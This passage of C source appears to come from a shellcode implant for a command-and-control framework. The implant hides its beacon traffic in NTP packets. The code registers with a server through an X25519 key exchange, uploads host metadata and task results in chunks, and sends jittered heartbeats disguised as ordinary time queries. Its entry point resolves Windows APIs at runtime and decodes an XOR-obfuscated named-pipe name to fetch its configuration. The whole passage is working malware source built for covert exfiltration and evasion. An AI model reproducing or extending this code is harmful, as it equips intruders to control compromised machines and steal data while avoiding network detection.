            metadata = (uint8_t*)api.VirtualAlloc(0, meta_len, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
            if (metadata) sc_memcpy(metadata, cached_meta, meta_len);
        }

        uint8_t *payload = 0;
        uint32_t payload_len = 0;
        uint8_t msg_type;

        if (!registered && metadata && meta_len > 0) {
            msg_type = MSG_REGISTER;
            payload_len = 32 + meta_len;
            payload = (uint8_t*)api.VirtualAlloc(0, payload_len, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
            if (payload) {
                sc_memcpy(payload, agent_pub, 32);
                sc_memcpy(payload + 32, metadata, meta_len);
            }
        } else if (!registered && self_meta) {
            msg_type = MSG_REGISTER;
            payload_len = 32 + self_meta_len;
            payload = (uint8_t*)api.VirtualAlloc(0, payload_len, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
            if (payload) {
                sc_memcpy(payload, agent_pub, 32);
                sc_memcpy(payload + 32, self_meta, self_meta_len);
            }
        } else if (data_out && data_out_len > 0) {
            msg_type = MSG_DATA_UP;
            payload_len = 4 + meta_len + data_out_len;
            payload = (uint8_t*)api.VirtualAlloc(0, payload_len, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
            if (payload) {
                sc_memcpy(payload, &meta_len, 4);
                sc_memcpy(payload+4, metadata, meta_len);
                sc_memcpy(payload+4+meta_len, data_out, data_out_len);
            }
        } else {
            msg_type = MSG_HEARTBEAT;
            payload = 0; payload_len = 0;
        }

        /* Decide: send plain NTP, single extension, or chunked */
        if (msg_type == MSG_HEARTBEAT) {
            int plain_threshold = 5 - ((cfg->extension_ratio * 5 + 50) / 100);
            if (cycle % 5 < plain_threshold) {
                ntp_send_plain(&ctx);
            } else {
                int burst;
                do {
                    uint8_t rtype = 0;
                    int rplen = 0;
                    uint8_t *resp = ntp_send_ext(&ctx, MSG_HEARTBEAT, 0, 0, &rtype, &rplen);
                    handle_server_response(pctx, &registered, rtype, rplen, resp, &cs);
                    burst = (rtype == MSG_CHUNK_START || rtype == MSG_CHUNK);
                    if (resp) api.VirtualFree(resp, 0, MEM_RELEASE);
                    if (burst) api.Sleep(50);
                } while (burst);
            }
        } else if (payload && payload_len > CHUNK_THRESHOLD) {
            ntp_send_chunked(&ctx, msg_type, payload, payload_len, &registered, pctx, &cs);
        } else if (payload && payload_len > 0) {
            uint8_t rtype = 0;
            int rplen = 0;
            uint8_t *resp = ntp_send_ext(&ctx, msg_type, payload, payload_len, &rtype, &rplen);

            if (msg_type == MSG_REGISTER && rtype == MSG_ACK && rplen >= 32 && resp) {
                x25519_scalarmult(ctx.shared_secret, agent_priv, resp);
                ctx.has_shared_secret = 1;
                ctx.nonce_counter = 0;
                registered = 1;
            } else {
                handle_server_response(pctx, &registered, rtype, rplen, resp, &cs);
            }
            if (resp) api.VirtualFree(resp, 0, MEM_RELEASE);
        }

        if ((msg_type == MSG_DATA_UP || msg_type == MSG_REGISTER) && payload)
            api.VirtualFree(payload, 0, MEM_RELEASE);
        if (metadata) { api.VirtualFree(metadata, 0, MEM_RELEASE); metadata = 0; }
        if (data_out) { api.VirtualFree(data_out, 0, MEM_RELEASE); data_out = 0; }

        /* Result drain: poll pipe multiple times to catch all pending results.
           Each result found is sent back immediately via NTP. */
        {
            int consec_empty = 0;
            for (int rpoll = 0; rpoll < 10; rpoll++) {
                api.Sleep(300);
                uint8_t *extra_data = 0; uint32_t extra_len = 0;
                if (pipe_request_result(pctx, &extra_data, &extra_len) != 0) goto loop_exit;

                if (extra_data && extra_len > 0) {
                    consec_empty = 0;
                    uint32_t up_len = 4 + cached_meta_len + extra_len;
                    uint8_t *up_buf = (uint8_t*)api.VirtualAlloc(0, up_len, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
                    if (up_buf) {
                        sc_memcpy(up_buf, &cached_meta_len, 4);
                        if (cached_meta) sc_memcpy(up_buf+4, cached_meta, cached_meta_len);
                        sc_memcpy(up_buf+4+cached_meta_len, extra_data, extra_len);

                        if (up_len > CHUNK_THRESHOLD) {
                            ntp_send_chunked(&ctx, MSG_DATA_UP, up_buf, up_len, &registered, pctx, &cs);
                        } else {
                            uint8_t rt2 = 0; int rp2 = 0;
                            uint8_t *rsp2 = ntp_send_ext(&ctx, MSG_DATA_UP, up_buf, up_len, &rt2, &rp2);
                            handle_server_response(pctx, &registered, rt2, rp2, rsp2, &cs);
                            if (rsp2) api.VirtualFree(rsp2, 0, MEM_RELEASE);
                        }
                        api.VirtualFree(up_buf, 0, MEM_RELEASE);
                    }
                    api.VirtualFree(extra_data, 0, MEM_RELEASE);
                    continue;
                }

                if (extra_data) api.VirtualFree(extra_data, 0, MEM_RELEASE);
                consec_empty++;
                if (consec_empty >= 4) break;
            }
        }

        uint32_t sleep_ms = cfg->sleep_ms;
        if (cfg->sleep_random_ms > 0) {
            uint32_t rand_val;
            sc_random_bytes((uint8_t*)&rand_val, 4);
            sleep_ms += rand_val % cfg->sleep_random_ms;
        }
        api.Sleep(sleep_ms);
        cycle++;
    }

loop_exit:
    if (cs.buf) api.VirtualFree(cs.buf, 0, MEM_RELEASE);
    if (native_meta) api.VirtualFree(native_meta, 0, MEM_RELEASE);
    if (self_meta) api.VirtualFree(self_meta, 0, MEM_RELEASE);
    api.closesocket(sock);
}

/* ── SHELLCODE ENTRY POINT ────────────────────────────────────── */

void __attribute__((section(".text$A"), stdcall)) shellcode_entry(void)
{
    if (sc_resolve_apis() != 0)
        return;

    static char pipe_name_buf[64] = {
        '\xE4','\xFE','\xFA','\xF5','\xFA','\xE3','\xFA','\xEF',
        '\xF5','\xE4','\xEB','\xE7','\xEF','\xF5','\xE7','\xEB',
        '\xF8','\xE1','\xEF','\xF8','\xF5','\xF8','\xEF','\xFA',
        '\xE6','\xEB','\xE9','\xEF','\xF5','\xE7','\xEF','\xF5',
        '\x9A','\x9A','\x9A','\x9A','\x9A','\x9A','\x9A','\x9A',
        '\x9A','\x9A','\x9A','\x9A','\x9A','\x9A','\x9A','\x9A',
        '\x9A','\x9A','\x9A','\x9A','\x9A','\x9A','\x9A','\x9A',
        '\x9A','\x9A','\x9A','\x9A','\xAA','\xAA','\xAA','\xAA'
    };
    for (int xi = 0; xi < 64; xi++) pipe_name_buf[xi] ^= 0xAA;

    pipe_ctx_t pipe;
    if (pipe_connect(&pipe, pipe_name_buf, 10000) != 0) {
        for (int retry = 0; retry < 10; retry++) {
            api.Sleep(500);
            if (pipe_connect(&pipe, pipe_name_buf, 5000) == 0)
                goto pipe_ok;
        }
        return;
    }
pipe_ok:

    uint8_t *config_data = 0;
    uint32_t config_len = 0;
    if (pipe_read_initial_config(&pipe, &config_data, &config_len) != 0) {
        pipe_close(&pipe);
        return;
    }

    uint32_t config_seq_id = 0;
    if (config_len > 5) {
        uint32_t parent_len;
        sc_memcpy(&parent_len, config_data + 1, 4);
        if (parent_len + 5 <= config_len) {
            uint32_t seq_len = 0;
            const uint8_t *seq_ptr = find_tlv_child(config_data + 5, parent_len, 0x02, &seq_len);
            if (seq_ptr && seq_len >= 4)
                sc_memcpy(&config_seq_id, seq_ptr, 4);
        }
    }

    ntp_config_t config;
    if (parse_config(config_data, config_len, &config) != 0) {
        if (config_data) api.VirtualFree(config_data, 0, MEM_RELEASE);
        pipe_close(&pipe);
        return;
    }
    if (config_data) api.VirtualFree(config_data, 0, MEM_RELEASE);

    /* Send config ACK */
    {
        uint8_t resp_children[32];
        uint32_t roff = 0;
        uint8_t not_request = 0x00;
        resp_children[roff++] = 0x01;
        uint32_t one = 1; sc_memcpy(resp_children + roff, &one, 4); roff += 4;
        resp_children[roff++] = not_request;
        resp_children[roff++] = 0x02;
        uint32_t four = 4; sc_memcpy(resp_children + roff, &four, 4); roff += 4;
        sc_memcpy(resp_children + roff, &config_seq_id, 4); roff += 4;
        resp_children[roff++] = 0x03;
        sc_memcpy(resp_children + roff, &one, 4); roff += 4;
        uint8_t success = 0x01;
        resp_children[roff++] = success;

        uint8_t resp_msg[64];
        resp_msg[0] = 0x20;
        sc_memcpy(resp_msg + 1, &roff, 4);
        sc_memcpy(resp_msg + 5, resp_children, roff);
        uint32_t resp_len = 5 + roff;
        pipe_write_msg(&pipe, resp_msg, resp_len);
    }

    /* Keepalive */
    {
        uint8_t *ka = 0; uint32_t kal = 0;
        pipe_request_result(&pipe, &ka, &kal);
        if (ka) api.VirtualFree(ka, 0, MEM_RELEASE);
    }

    ntp_loop(&pipe, &config);
    pipe_close(&pipe);
}
